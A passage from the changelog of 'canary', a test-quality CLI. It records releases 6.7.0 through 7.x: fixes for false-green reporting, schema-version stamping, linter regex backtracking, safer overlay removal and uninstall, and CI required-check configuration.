  `schema_version`.** The reader has always refused a `schema_version` it does
  not understand — but the store's own serializer never wrote the field, so the
  guard could only ever fire on rows written by _somebody else's_ writer. Every
  row the local store has ever appended was unversioned, which meant the guard
  was structurally incapable of protecting the one history it owns. Nothing was
  broken while `SCHEMA_VERSION` stayed at `2`; the damage was scheduled for the
  next bump, when every legacy row would have been read as the new version and
  silently misinterpreted. The stamp now lives in the one serializer every local
  writer goes through, so it is a property of the format rather than something
  each writer has to remember. The `#538` entry under **Removed** in this same
  release originally recorded that these rows "no longer carry a
  `schema_version` field" — that described the bug rather than the intent, and
  has been corrected there: they do carry it, as of this release. `serializeRun`
  / `serializeTestResult` are deliberately unchanged — they map to the remote
  store's table columns, which have no such field. ([#701])

- **An unversioned history row now reads as the version it was written at, not
  as "current".** `resolveSchemaVersion` resolves a missing `schema_version` to
  the frozen `LEGACY_UNVERSIONED_SCHEMA_VERSION = 2` — a historical fact (v2 is
  the only version this store has ever had, and every row after the fix above is
  stamped), not a default that tracks the current version. Nothing changes today
  because the two numbers are equal. What changes is the next bump: legacy rows
  will be **refused loudly** instead of reinterpreted under semantics they were
  never written for, which forces that bump to ship a real migration. A loud
  refusal a maintainer must answer beats a silent wrong answer nobody sees.
  ([#701])

- **`canary analyze` honours `--db-url` / `CANARY_HISTORY_DB_URL` instead of
  apologising for ignoring them.** The flags were accepted and then answered
  with `note: --db-url is ignored by analyze; it reads local NDJSON only.` That
  note was the correct interim behaviour — silently reading a different data
  source would be far worse — but a flag that is accepted and ignored is the
  product-lies class one layer down, and it existed only because
  `AnalysisEngine` held the synchronous store contract while every other history
  consumer had moved to the async one. `AnalysisEngine.run` and the five
  `analyze` report paths are async now and obtain their backend from the shared
  `makeStore()`, which closes ADR 0013 Decision 4: `NdjsonHistoryStore` is
  reachable only through `LocalAsyncAdapter`, so "do not program against it" is
  structural rather than a review convention. The six byte-exact report goldens
  are unchanged, which is the proof this was a mechanical conversion. ([#390],
  [#711])

- **Honouring `--db-url` would have created a quieter lie, so the three
  raw-record reports now name themselves as unverifiable.** `spikes`,
  `common-failures` and `regression-candidates` are computed by walking whole
  run records via `readAll()`, which only the local NDJSON backend implements —
  the engine previously duck-typed for it and returned `[]` when absent. Against
  a remote backend that renders as an empty report, which is indistinguishable
  on screen from a measured all-clear: a zero denominator wearing a clean face
  (#508). `readAll?()` is now an explicit optional capability on
  `AsyncHistoryStore`, carrying the same doctrine as `countRuns?()` — absent
  means UNKNOWN, never zero — and each affected command prints a `cannot verify`
  notice naming the section it could not compute plus the ones that do work
  against that backend. `digest` partially succeeds, so it renders its measured
  flake leaderboard and names the rest. The exit stays 0 (advisory) and `--json`
  keeps stdout parseable with the notice on stderr. ([#711])

- **`canary uninstall` is discoverable again: it appears in `canary --help`, and
  `canary uninstall --help` answers instead of erroring.** The command shipped
  in 7.0.0 routable and fully functional, but two hand-maintained lists had to
  agree and nothing asserted that they did: `TS_COMMANDS` in `npm/src/router.ts`
  decides what the npm shim handles natively, and the commander stubs in
  `ts/src/cli.ts` decide what the engine lists in `--help`. `uninstall` was in
  the first and not the second, so `canary --help | grep -c uninstall` returned
  `0` — the one place a user looks to discover a command never mentioned it.
  Because the router dispatches `uninstall` before commander sees the argv,
  `--help` also arrived at the handler as a plain token and was rejected as an
  unknown option; asking how a command works is not a usage error, so
  `--help`/`-h` now print the scopes and exit 0. The **class** is closed rather
  than the instance: a conformance test enumerates `TS_COMMANDS` from its
  declaration and asserts every entry appears in the engine's help, so the next
  TS-handled command cannot land routable-but-invisible the same way. ([#730])

- **`review-test` and `flake-check` abstain on a path they cannot read, instead
  of printing a raw Node stack.** Both passed the path straight to
  `StaticLinter`, so `readFileSync` threw out of the command handler: an ENOENT
  stack and exit 1. Not false green — a consumer gating on `$?` still failed —
  but exit 1 means "I found findings", and here the denominator collapsed to
  zero; nothing was inspected at all. Both now take the shape `vacuity-check`
  and `promote-check` already use: an errno-coded read failure becomes a skip
  entry reading `could not be read (ENOENT)`, and a run that opened no file at
  all exits 3 (ADR 0009) with the cause named on the summary line. A directory
  where only _some_ files were unreadable still reports its real result, with
  the dropped files rendered rather than quietly shrinking what "clean" covered.
  A fault carrying no errno code still throws — swallowing an unknown one is how
  a scanner learns to go quiet. ([#704])

- **The dead-link checker no longer scans files git is ignoring.** Found on
  `main` within minutes of #696 merging: `scripts/check_doc_links.mjs` walked
  `.github/instructions/`, a gitignored directory an editor extension writes,
  and reported two dead links to workflows this repo does not have. The result
  was a suite that passed in CI and failed on a laptop, over a file no commit
  could fix. `SKIP_DIRS` could not have covered it — that list names directories
  every checkout shares, where an ignored path is whatever a given machine
  happens to have lying around. The walk now consults `git check-ignore`.
  Outside a work tree (a tarball export, a vendored copy) there are no ignore
  rules to apply, so every file is scanned — treating a missing `.git` as
  "ignore everything" would turn it into a silent pass, the exact failure the
  script exists to prevent. This is #688 read backwards: there, gitignored
  source was invisible to a gate that needed to see it; here, gitignored prose
  was visible to one that must not. Both come of never stating the denominator.
  ([#686], [#688])

- **Catastrophic backtracking in the static linter's string strippers.** Both
  `STRING_LITERAL` and the new `TEMPLATE_LITERAL` were written as
  `(?:\\.|[^delim])*`, whose two branches BOTH match a backslash — so every
  backslash doubles the parses the engine must try, and an unterminated literal
  makes it try all of them. Measured: a line `const p = 'C:` followed by 42
  backslashes and no closing quote took **5.9 seconds** inside
  `StaticLinter.lint`; 36 backslashes took 142ms; ~55 is minutes. Reachable
  without contrivance, because `blankMultilineStrings` blanks only the lines
  _between_ delimiters, so a multi-line template's opening line — the one
  carrying the escapes — always arrives at the single-line stripper intact. A
  Windows-path or escaped-JSON fixture is enough to hang `review-test` and every
  command built on it. Both are now one unambiguous alternation per quote style
  (`[^q\\\n]` or `\\[\s\S]`, disjoint by construction), so matching is linear.
  ([#605])

- **An unreadable input crashed with a raw stack and exited 0.** `vacuity-check`
  and `promote-check` let `readFileSync` throw out of the command handler, so a
  missing path printed an ENOENT stack _and exited 0_ — a gate that could not
  open its input reporting success, which is the exact false-green shape both
  commands exist to detect. "Cannot read" is now an abstention naming its cause
  (exit 3, `1 skipped: <path> [could not be read (ENOENT)]`). Only errno-shaped
  codes degrade this way: keying off "has a string `code`" also swept in Node
  programmer errors (`ERR_INVALID_ARG_TYPE`), which turned a genuine internal
  defect into a clean-looking abstention. `review-test` and `flake-check` have
  the same crash and are tracked in [#704] — they exit 1, so they are not
  false-green. ([#612], [#477])

- **`blankStrings` in `static-linter.ts` never knew about backtick template
  literals.** Only `'` and `"` were blanked, so a single-line template literal —
  the normal shape of fixture data in a TS suite — was read as live code by
  every per-line rule. The multi-line stripper did not cover it either: it
  blanks the interior of a run whose delimiter count is _odd_, so a balanced
  one-line literal fell through both. Measured on canary's own suite, this was
  **16 of 33 findings** across `FLAKE-001/002/003/004` and the `LINT-*` family —
  half the linter's output on this repository was its own test data. `${...}`
  substitutions are preserved rather than blanked, because they are the one part
  of a template literal that executes; blanking them would be an abstention
  wearing a false positive's clothes. Same "data must never act as code" defect
  as `canary-blackhawk`'s pragma parser, one module over. ([#605])

- **`pattern-matcher.ts` could not see an ESM or CJS test suite.** Its
  `FILE_PATTERNS` globs covered `.ts`/`.js` only, so a project whose suite is
  `.mjs`/`.cjs`/`.mts`/`.cts` scanned to `test_count: 0` — a value no consumer
  can distinguish from "this project has no tests", after which every caller
  branching on `isEmpty()` silently falls back to generic conventions. This is
  the discovery-denominator class of [#566] one module deeper than the copy that
  was fixed there: `cli-commands.ts` learned the extensions, this one never did.
  The globs are now derived from `JS_TEST_EXTENSIONS` instead of hand-listed,
  and `pattern-matcher.test.ts` asserts the coverage against that shared list —
  no suite in this repo is `.mjs`/`.cjs`, so CI can never trip over this class
  by accident. ([#605])

- **Source code hidden from the architecture gate is now a build failure.** The
  arch analyzer skips 55 directory names outright — `coverage`, `dist`, `build`,
  `bin`, `out`, `target`, `deps`, `obj`, `vendor` and more — so a source
  directory whose name collides is never walked and every line in it is
  invisible to `module-size`, `complexity` and the rest. This fails **open**:
  naming a directory `ts/src/guardian/coverage/` dropped the reported
  `module-size` by 1822 lines, exactly the size of the code that had just moved
  there, while `ts/.gitignore` made the same files unstageable and invisible to
  prettier. `scripts/source-visibility.mjs` now guards both mechanisms against
  the real tree and prints the exact line count the gate cannot see; it abstains
  with exit 3 rather than passing when it enumerates nothing. ([#688])
- **The arch gate no longer recommends the wrong mechanism.** On a baseline trip
  it pointed at the `refresh-baseline` label; this repo clears architecture
  growth with a per-PR allowance in `.harness/arch/allowances/`. Four
  independent pull requests (#680, #682, #683, #687) read that annotation,
  believed it, and reached the wrong conclusion in a single afternoon — one of
  them after correctly verifying the failure against a pristine `main`. The
  allowance is now named first, the label is marked as the maintainer
  escalation, the regression line labels its operands instead of printing an
  arrow that reads as a delta it is not, and an older harness CLI (which ignores
  allowance files entirely) is warned about. ([#689])
- **The PR-time-vs-post-merge gap in the architecture ratchet is recorded and
  bounded.** A green PR check measures head merged into `main` as of the last
  push to the PR branch; base movement re-runs nothing, so the identical commit
  can fail once merged — which is what happened to #660 and was then inherited
  by #663. `.github/required-checks.json` now records the branch-freshness
  policy and its reasoning, and a test keeps every required workflow running on
  `push: main` so a stale green surfaces there rather than as the next PR's
  failure. ([#678])
- **Two live docs described processes that no longer exist.**
  `docs/guides/python-release-checklist.md` was a checklist for the release path
  deleted in the v6.0.0 Python→TypeScript cutover: every step named something
  absent (`pyproject.toml`, `python3 -m pytest tests/unit`,
  `ruff check agent tests`, `scripts/check_removed_symbols.py` — now `.mjs` —
  and a `build-binaries` PyInstaller job, where `release.yml` has only `publish`
  and `advance-latest`). Nothing linked to it, so it is deleted rather than
  banner-capped: a checklist nobody can follow is worse than no checklist.
  `docs/specs/skill-discovery.md`'s workflow-template summary predated two
  merged changes and now records both — the `withheld` outcome, where a skill
  skipped as locally edited installs none of its templates ([#667]), and the
  resolved shape **set** a prefixed entry matches against rather than a single
  shape ([#504]). The `different → reported` case is also split into the
  `outdated` / `conflict` statuses the migrator actually emits. ([#691])
- **Neither surface was reachable by any detector.** `harness`'s drift check
  scopes to `docs/**` + `**/README.md`, so `AGENTS.md`, `CHANGELOG.md`, and
  every `SKILL.md` are unread and rot invisibly. Widening
  `entropy.drift.docPaths` is the fix, but it waits on [#686] — the detector's
  fence-blindness and emoji-anchor-slug defects would turn a wider glob into a
  wave of false positives.

[#691]: https://github.com/bop-clocktower/canary/issues/691

## [7.0.0] - 2026-08-12

Two commands now refuse input they previously accepted, which is what makes this
a major. Both old behaviours were defects — one destroyed a user's work, the
other silently matched nothing — but a script that relied on either will now
exit non-zero, and that deserves a version number a consumer cannot miss.

The rest of the release is the largest correctness batch since the v6 cutover:
seventeen merged pull requests, most of them closing false-green paths where a
tool reported success over work it had not done.

### Added

- **`canary uninstall` enumerates the install footprint and removes what it
  safely can.** A full install scatters artifacts across seven locations and two
  of them belong to other owners, so the command reports everything, removes the
  overlays / orphaned plugin caches / project state it owns, and prints the
  exact command for the CLI binary and the Claude Code plugin registration
  rather than pretending to handle them. A scope flag (`--global` / `--project`
  / `--all`) is required — the same command inside a repo could mean either —
  and nothing is written without `--apply`. Two protections are deliberate: the
  plugin cache Claude Code is currently registered against is never deleted
  (that breaks the editor; deregister first and it sweeps as an orphan on the
  next run), and `tests/generated/` plus `.canary/quarantine.json` are reported
  but kept unless `--include-generated` is passed, because they can hold
  unpromoted work. The registered version is read from
  `installed_plugins.json`'s `installPath`, never inferred by sorting — on the
  machine this was built against, six versions were cached and the registered
  one was not the newest. `.mcp.json` is edited surgically, removing only the
  `canary-mcp` key. ([#523])
- **`coverage.json` producers can declare `instrumented_lines`.** The contract
  had no way to say "this line was never instrumented", only "this line is not
  covered", so a producer transcoding lcov into the format reproduced the #655
  defect on the consumer side: the non-instrumented lines it dropped came back
  as coverage gaps, at the `coverage-verified` label. A file entry may now
  declare the lines its tool actually measured, and a changed line outside that
  set is scored by neither side of the ratio — the lcov rule, opted into
  per-file. The field is optional and additive: a document without it is read
  exactly as before, so no existing producer changes behaviour and the frozen v1
  semantics stand. ([#657])
- **`guardian validate-coverage` warns when a document cannot express a miss.**
  A report leaning on `covered_lines`, with no declared instrumentation and no
  unhit line recorded, is silently ambiguous — every line it omits becomes a
  reported gap downstream while the producer sees success. It is scoped to that
  shape deliberately: a `line_hits` document with no zeros is what a
  fully-covered file looks like, and warning there would fire on correct
  documents. Advisory unless `--strict`. ([#657])
- **`canary doctor` checks the Claude Code plugin version.** Canary ships
  through two independent streams and `canary upgrade` can only move one of
  them, so a current CLI told the user nothing about a plugin cached several
  versions back. The new `engine:plugin-version` check compares the installed
  plugin against the marketplace clone and prints **both** update commands,
  because refreshing the marketplace alone reports success and leaves the cached
  plugin untouched — the trap that made the skew invisible. Skipped, not failed,
  when no plugin is installed. ([#522])

### Changed

- **Identifiers renamed so units and contracts are visible at the call site.** A
  `naming-craft` pass over the recently-changed surface found five names that
  could be misread where they are used; all five are internal, so no published
  API moves (`canary-test-cli` exports only `./reporter`). Two unrelated
  exported types were both called `Finding` — the static linter's finding
  (interface) and the guardian's coverage/weak-test finding (class) — so a
  signature reading `Finding[]` did not say which contract applied; they are now
  `LintFinding` and `GuardianFinding`. `lintableFramework` became
  `frameworkForPath`: it returns `string | null`, but the adjective name read as
  a predicate and invited `if (lintableFramework(p))`, which silently treats the
  abstention `null` as a plain falsy — the false-green shape the function's own
  doc comment warns about. And the report builders in `analysis/reports.ts`
  formatted their units into the output while leaving the parameters unitless,
  so `window`, `delta`, and `minRate` became `windowRuns`, `deltaPp`, and
  `minRatePct`. The `--window` / `--delta` / `--min-rate` CLI flags are
  deliberately unchanged. New tests pin the unit semantics, cover
  `frameworkForPath`'s null-abstention contract (previously untested), and guard
  against the `Finding` collision returning.
- **`canary analyze` flags now name their unit, with the old spellings kept as
  deprecated aliases.** The three numeric thresholds printed a unit they never
  accepted in the name: the report reads `window: 30 runs`, `20.0pp increase`
  and `≥ 10.0%`, but a user typing `--window 7` could not tell whether that
  meant runs, days or hours, and `--delta 20` — a percentage-POINT threshold
  wearing a percentage's clothes — is the difference between firing and staying
  silent on a failure rate moving 5% → 6%. The canonical flags are now
  `--window-runs`, `--delta-pp` and `--min-rate-pct`, following the convention
  #670 set one layer down. **The old names keep working:** `--window`, `--delta`
  and `--min-rate` still work and still take the same values, but they print a
  note on stderr naming the replacement, and the canonical flag wins if both are
  given. Every analyze option also gained a help description — a blank one is
  how the silence survived — and the three thresholds now validate: a window
  that is not a whole count of runs, or a rate outside 0-100, is a usage error
  (exit 2) rather than a `NaN` threshold that quietly matches nothing. The
  engine's `RunOptions` follow the same names (`windowRuns`, `deltaPp`,
  `minFlakeRatePct`), which retires the mapping comment #670 left behind.
  ([#673])
- **One shared argument parser backs every skill CLI.** Five skills hand-rolled
  the same `parseArgs` loop and the same bug class returned three consecutive
  rounds — structural rather than careless, since the pattern was copy-paste and
  each new skill inherited whichever version its author copied. Two of the
  hand-copied test blocks had already drifted into passing against buggy code.
  `agents/skills/lib/parse-args.mjs` now holds one implementation of the four
  shared invariants (null-prototype lookup, empty-value rejection, arity
  checking, `--flag=value`), and all seven `cli:` skills use it. The conformance
  suite **discovers** every `SKILL.md` declaring `cli:` rather than enumerating
  them, so a new skill is covered the moment it lands, and a CLI that hand-rolls
  its parser again exports no `CLI_SPEC` and fails the suite. Two latent bugs in
  `canary-shadow` were fixed on the way, including an `accept` map read off a
  plain object — a case labelled `toString` reported `accept` instead of
  `DIVERGE`, a parity tool silently suppressing a parity failure. ([#479])

### Fixed

- **A monorepo deploys overlay skills and workflows for every shape it has, not
  the one it does not.** Detection has walked workspace packages since #586, but
  the resulting `shapes` union was populated and never read: deployment still
  keyed off the scalar, which collapses to `unknown` the moment two packages
  disagree — so a repo with an e2e package and a unit package got only the
  `deploy_to: [all]` residue and no `<shape>:`-prefixed workflow at all.
  `deploySkills`, `installWorkflows` and `checkFreshness` now take the union.
  The overlay is walked once, so a skill matching two shapes is deployed once
  and `.deploy-manifest.json` is read and written exactly once however many
  shapes resolved. `migrate --check` resolves the same set `migrate` deploys —
  it was previously able to report "in sync" about skills it never examined,
  which is a false green in a drift gate — and its `--json` payload gains
  `shapes` alongside the unchanged scalar `shape`. An empty union behaves
  exactly as an undetected shape did before, so single-shape repos are
  unaffected. ([#504], part 1)
- **The pre-commit hook says when a gate did not run.** `markdownlint` and
  `prettier` both returned success when their binary was missing, so a clone
  without dependencies — or a worktree that symlinks only `ts/node_modules` —
  produced a commit that looked fully linted and was not checked at all. Each
  skip now names itself, says what was not checked, and names the CI gate that
  still covers it; `markdownlint` additionally resolves through
  `npx --no-install` before giving up, so the common worktree case runs instead
  of skipping. A dependency-less clone can still commit — it just can no longer
  do so silently. ([#650], [#564])
- **`canary overlay remove` no longer destroys local edits.** It called
  `fs.rmSync(..., { force: true })` unconditionally, so an overlay clone a user
  had customised was deleted with no warning and no way back — while
  `overlay update` refused to act on that same clone. The two together were a
  trap: the only command that would touch a modified overlay was the one that
  threw the work away. `remove` now takes `update`'s posture, through the
  `workingTreeStatus` helper both already shared: a dirty clone is refused with
  its path and how to proceed, an unreadable git status is treated as dirty (a
  clone whose state cannot be read is not one to delete blind), and `--force` is
  the explicit opt-in to delete anyway. A clone that is already gone still
  deregisters — there is nothing left to lose. `canary uninstall` now delegates
  to the same helper instead of reimplementing the check, so the two removal
  paths cannot drift apart again. ([#675])
- **`migrate --apply` no longer installs workflow templates for a skill it just
  skipped.** The run reported `skipped — local edits, not overwritten` and wrote
  that skill's declared `install_workflows:` templates into `.github/workflows/`
  in the same breath, so a consumer who deliberately de-listed or deleted a
  template got it reinstated on every sync. The install list is read from the
  **overlay's** copy of `SKILL.md`, so an edit to the consumer's own copy could
  never be heard — withholding is what makes it mean something. One
  `isLocallyEdited` predicate now backs both the deploy skip and the install
  gate, so the two phases cannot describe the same skill differently in one run.
  A new `withheld` status carries the reason into the markdown report and
  `--json`. An already byte-identical workflow is exempt (a no-op is not a
  finding), and withholding preempts `outdated`, whose "re-run with `--force`"
  advice would otherwise have talked a consumer into the overwrite the skip
  refused. `--force` remains the deliberate escape hatch. ([#667])
- **Composite-key separators are written as `\0` escapes, not literal NUL
  bytes.** A literal U+0000 in a file's first 8 KB makes git classify it as
  binary, and `workspace-detect.ts` did exactly that — its 292 lines merged as
  `Bin 0 -> 9800 bytes`, with no diff and no line-level review. `reports.ts` and
  `migrator.ts` share the idiom and escaped notice only because their NUL sits
  past byte 8192, where git stops sniffing. All three now use the escape:
  identical character at runtime, reviewable source text. A class-level guard
  makes the next composite key written with a literal byte fail in CI rather
  than ship unreviewable. ([#662])
- **The roadmap's one-line field contract now covers the archive and the
  shards.** `docs/roadmap-archive.md` sat in the shape the roadmap itself had
  already left: 60 of its 63 rows carried a wrapped `Summary`, with
  `prettier --check` reporting the file clean while holding it there. Because
  `roadmap-groom.mjs --apply` moves rows between the two verbatim, a groomed row
  made the archive prettier-dirty — blocking every later agent write — and a row
  moved back for reopened work would have returned truncated. The archive's 67
  wrapped fields are unwrapped (verified byte-identical after collapsing
  whitespace) and it joins `.prettierignore`. The guarded set is now derived
  **from** `.prettierignore` rather than a hardcoded path, so the exempted set
  and the guarded set are mechanically the same set; a committed
  `docs/roadmap.d/` shard with no ignore entry now fails. ([#661], [#630])

[#452]: https://github.com/bop-clocktower/canary/issues/452
[#455]: https://github.com/bop-clocktower/canary/issues/455
[#465]: https://github.com/bop-clocktower/canary/issues/465
[#472]: https://github.com/bop-clocktower/canary/issues/472
[#478]: https://github.com/bop-clocktower/canary/issues/478
[#479]: https://github.com/bop-clocktower/canary/issues/479
[#480]: https://github.com/bop-clocktower/canary/issues/480
[#487]: https://github.com/bop-clocktower/canary/issues/487
[#504]: https://github.com/bop-clocktower/canary/issues/504
[#522]: https://github.com/bop-clocktower/canary/issues/522
[#523]: https://github.com/bop-clocktower/canary/issues/523
[#564]: https://github.com/bop-clocktower/canary/issues/564
[#630]: https://github.com/bop-clocktower/canary/issues/630
[#650]: https://github.com/bop-clocktower/canary/issues/650
[#657]: https://github.com/bop-clocktower/canary/issues/657
[#661]: https://github.com/bop-clocktower/canary/issues/661
[#662]: https://github.com/bop-clocktower/canary/issues/662
[#667]: https://github.com/bop-clocktower/canary/issues/667
[#673]: https://github.com/bop-clocktower/canary/issues/673
[#675]: https://github.com/bop-clocktower/canary/issues/675
[#678]: https://github.com/bop-clocktower/canary/issues/678
[#688]: https://github.com/bop-clocktower/canary/issues/688
[#689]: https://github.com/bop-clocktower/canary/issues/689
[#707]: https://github.com/bop-clocktower/canary/issues/707

### BREAKING

- **`canary overlay remove` exits 1 on a clone with local edits**, where it
  previously deleted the clone and exited 0. Pass `--force` for the old
  behaviour. Any unconditional-cleanup script needs that flag added. A clone
  with no local edits is unaffected. ([#675])
- **`canary analyze`'s three numeric thresholds now validate their input.**
  `--window seven` produced a `NaN` threshold that quietly matched nothing and
  exited 0; it is now a usage error (exit 2). `--window-runs 0` and a rate
  outside 0-100 are likewise rejected. Invocations that appeared to work while
  measuring nothing will now fail loudly. The flag _names_ are backward
  compatible — `--window`, `--delta` and `--min-rate` still work as deprecated
  aliases. ([#673])

## [6.8.1] - 2026-08-10

A single consumer-reported defect in the guardian's highest-trust coverage tier,
plus the reason it survived: that tier had never run in canary's own CI.

### Changed

- **The PR Guardian workflow now runs at the `coverage-verified` tier on this
  repo.** It passed no `--coverage` at all, so every verdict canary posted on
  its own PRs came from the heuristic (filename) tier — 17 of the last 17
  guardian comments read "coverage was unavailable". The top rung of the
  fidelity ladder was never executed in canary's own CI, which is why a defect
  in it could only be found downstream by a consumer. The workflow now produces
  an lcov report, verifies it is non-empty before use, and hands it to
  `pr-check`. ([#655])

[#655]: https://github.com/bop-clocktower/canary/issues/655

### Fixed

- **`guardian pr-check` no longer counts non-instrumented lines as uncovered.**
  A changed line with no record in the coverage report — a comment, an import, a
  `type`/`interface` declaration, a blank line, a closing brace — was scored as
  a coverage miss. The effect was worst on wholly-new files, where every line is
  a changed line: a new module that was 100% covered in the very lcov the
  guardian was handed came back as almost entirely uncovered, at the
  highest-trust `coverage-verified` label and `critical` severity. The finding's
  size was exactly `file length − instrumented lines`. Such a line is now
  excluded from both sides of the ratio, and a unit with no coverable changed
  line abstains and falls through to a lower tier rather than reporting either a
  pass or a finding. lcov and Cobertura only — the `coverage.json` contract
  states that absence means uncovered, and is unchanged. ([#655])
- **Severity now grades against coverable lines, not every added line.** With
  the numerator corrected above, an added-line denominator diluted the share
  toward zero on files that are largely imports and types, understating grades
  in the opposite direction. ([#655])

## [6.8.0] - 2026-08-10

The theme of this release is findings that were never reported. Three separate
defects caused `review-test` and the PR guardian to return results that read as
clean while the analysis behind them had silently narrowed — a missing finding
looks exactly like no finding, which is why all three survived so long.

**If you run `review-test` or `flake-check` against a pytest suite, re-run it
after upgrading.** Any prior scan of a pytest file may have been incomplete; see
the LINT-006 entry below.

### Added

- **The PR guardian now reports what a _passing_ run declined to judge**
  ([#582](https://github.com/bop-clocktower/canary/issues/582)). Previously only
  the fully-abstaining path emitted a skip list. A run that checked 3 units and
  filtered out 5 emitted a payload describing only the 3 — `checked: 3` is true,
  and leaves a consumer unable to tell "this diff had 3 source files" from "this
  diff had 8 and the guardian declined to judge 5 of them".

  `GateMeta` now carries `skipped`, and the JSON renderer emits it
  **unconditionally** — `[]` when nothing was dropped. An omitted key would make
  "skipped nothing" indistinguishable from "producer predates this field", which
  is the ambiguity the field exists to remove. The analysis record carries it
  too, so suppression classes can be measured over time.

  **`schemaVersion` moves 1.1 → 1.2**, additive. Consumers reading `skipped`
  should treat its absence as "unknown", not as "nothing was filtered".

### Changed

- **`harness roadmap sync` now fails loudly when its label filter leaves it
  nearly blind** ([#595](https://github.com/bop-clocktower/canary/issues/595)).
  Sync filters the tracker by label and printed how many tickets that left — at
  filing time, "2 of 30". True, on screen, and a pass. Nothing failed, and sync
  sat one `--apply` away from filing 30 duplicate issues for shipped work. The
  check is a config invariant rather than a coverage ratio, because most open
  issues legitimately are not roadmap rows and any ratio low enough to tolerate
  that would sit below the case it exists to catch.

- **`review-test` and the entropy scan now resolve entry points from an explicit
  model** ([#544](https://github.com/bop-clocktower/canary/issues/544),
  [#638](https://github.com/bop-clocktower/canary/issues/638)). Auto-detection
  failed in repositories without a root `package.json` and the checks reported a
  status rather than an abstention.

### Fixed

- **LINT-006 reported the wrong line, and on pytest suites silently missed
  findings entirely**
  ([#633](https://github.com/bop-clocktower/canary/issues/633),
  [#644](https://github.com/bop-clocktower/canary/pull/644)). Two causes, one
  per language half, and the second is the serious one.

  On JS/TS the test-function pattern opened with `(?:^|\s)`, which _consumes_
  the character before `it`/`test`. On any line but the first that character is
  the previous line's newline, so every finding was attributed one line too
  high. Annoying, but visible.

  On pytest the pattern is `^`-anchored and was assumed safe. Its indent group
  was `\s*`, and `\s` matches a newline — so a match began at the first of any
  run of blank lines above the `def`. PEP 8 mandates those blank lines, making
  this the _normal_ case rather than an edge one. The same bad offset also
  corrupted the computed indent, which made the "next `def` at the same indent"
  body boundary un-matchable: the body then ran to end-of-file and could borrow
  a **later** test's `assert`. An assertion-free test sitting above another test
  was therefore reported as having assertions, and no finding was emitted. A
  clean report on a pytest file was not evidence of a clean file.

- **LINT-006 mined test names out of string literals**
  ([#590](https://github.com/bop-clocktower/canary/issues/590)). Text inside
  string and template-literal spans was scanned as if it were code, so a fixture
  containing the word `it(` produced findings against tests that do not exist.
  Literal spans are now blanked before the scan by a dedicated `string-literals`
  module rather than by ad-hoc escaping at each call site.

### Known issues

- Complexity metrics reported by `harness check-arch` may be inflated or absent
  for functions whose bodies contain braces inside strings, comments or generic
  return types, and `if`/`for`/`while` may appear as function names. This is an
  upstream defect in `@harness-engineering/cli`
  ([harness-engineering#1329](https://github.com/Intense-Visions/harness-engineering/issues/1329),
  tracked here as [#587](https://github.com/bop-clocktower/canary/issues/587)).
  It affects this project's own CI only; no canary output is derived from it.

## [6.7.1] - 2026-08-07

### Fixed

- **The TestTracker reporter no longer emits duplicate `full_title` values,
  which silently took a consuming suite dark**
  ([#599](https://github.com/bop-clocktower/canary/issues/599)). TestTracker's
  ingest holds a unique index on `(run_id, full_title)` and rejects the **whole
  run** on a collision. The reporter keyed its in-flight map by `test.id` —
  genuinely unique — but a title is not: a Playwright `dependencies:` setup
  project runs in full in _every_ shard, so a `merge-reports` payload over a
  sharded matrix legitimately carries the same setup title once per shard.

  The failure mode is what makes this worth a patch release. The reporter is
  deliberately non-fatal, so the CI job stays **green** while nothing is
  ingested at all — a consuming suite ran four consecutive nightlies with every
  push rejected and its dashboard stuck on `NEVER REPORTED`. A run count of zero
  is an abstention, not a pass.

  Results are now collapsed by `full_title` before the totals are counted, so
  `totals` always describes the rows actually sent. The merged row stays honest:
  worst status wins (`failed` > `flaky` > `passed` > `skipped`) so it can never
  look healthier than its parts, the first real error is preserved so the SDET
  still sees why it failed, and duration and retries take the max rather than
  the last-seen value. Suites whose results were already unique are unaffected —
  the collapse is a no-op.

## [6.7.0] - 2026-08-06

### Added

- `ts/test/agent-artifact-ignores.test.ts` — asserts that the machine-local
  state agent tooling writes into this repo stays out of it. Sixteen artifact
  paths are checked individually via `git check-ignore`, so a partial regression
  names the path that slipped; a companion assertion requires the tracked shared
  config (`.claude/settings.json`, `.cursor/mcp.json`, the workflows) to be
  **un**ignored, which is the guard against over-correcting. A third checks
  nothing is tracked _today_, since `.gitignore` has no effect on an
  already-tracked file. The un-ignored assertion earned itself on its first run
  by catching a blanket `.cursor/` rule that would have swallowed the shared
  `mcp.json` beside the telemetry.
- `ts/test/node-engines-floor.test.ts` — holds four declarations of the Node
  floor together: `npm/package.json` `engines.node`, the README badge, the
  README install prose, and the `setup-node` version in `release.yml`. The
  version badge is out of scope in `version-consistency.test.ts` as a "display
  artifact" — correct there, since `bump-version.mjs` stamps it. Nothing stamps
  the _node_ badge, which is why it read `python-3.11+` for six releases and
  then `18+`. An unstamped badge is a declaration.
- `npm/scripts/__tests__/node-floor-guard.test.js` — pins the runtime guard: the
  floor is read from `engines.node` rather than hardcoded (a hardcoded copy
  would be a fourth thing to drift), the message names both versions and a
  remedy, an unparseable version abstains rather than false-blocks, and the
  guard textually precedes the engine require.
- **`dogfood.yml` job E — "Node floor is enforced (unsupported runtime)".**
  Packs the tarball on the supported Node, switches to `floor - 2`, installs,
  and asserts the guard fires: a clean exit means the floor is unenforced, and a
  `SyntaxError` means the guard ran too late. The unsupported version is derived
  from `engines.node`, so raising the floor moves the test with it. No unit test
  can prove a guard survives module-load ordering in a real install.

### Changed

- **CI checks can now stop a merge to `main`** (#542). The `main` ruleset
  contained no `required_status_checks` rule at all — not a missing entry, the
  rule type was absent — so every check this repo runs was advisory. PR #540 was
  merged by auto-merge while `markdownlint` was reporting `FAILURE`; auto-merge
  fires once the _required_ checks pass, and with none required it fires as soon
  as the PR exists. `main` went red and stayed red until #541. The check was not
  wrong: it caught four real MD040/MD033 violations and was overruled by
  configuration. (The classic `branches/main/protection` endpoint returns
  `404 Branch not protected`, so an audit through the old endpoint concludes
  nothing is configured at all — which is how this survived.)

  Thirteen checks are now required, and `.github/required-checks.json` is the
  in-repo record of which and why, with the GitHub ruleset as the copy that
  enforces it. Promoting a check meant also removing its path filter: a required
  check behind `paths:` never reports on a PR outside those paths, so GitHub
  shows it as "Expected — waiting for status" and the PR can never merge. #542's
  own proposal named `docs-lint` among the checks to promote, and `docs-lint`
  was path-filtered — following it verbatim would have deadlocked every
  code-only PR while fixing the gate. `docs-lint`, `harness-architecture`,
  `harness-security` and `validate-plugin` now run on every PR; the security
  scan's `push` filter went too, since a scan that skips itself on some pushes
  to `main` leaves `main` unscanned for exactly the changes nobody classified as
  security-relevant.

  Every check-producing job is classified as required, or advisory with a stated
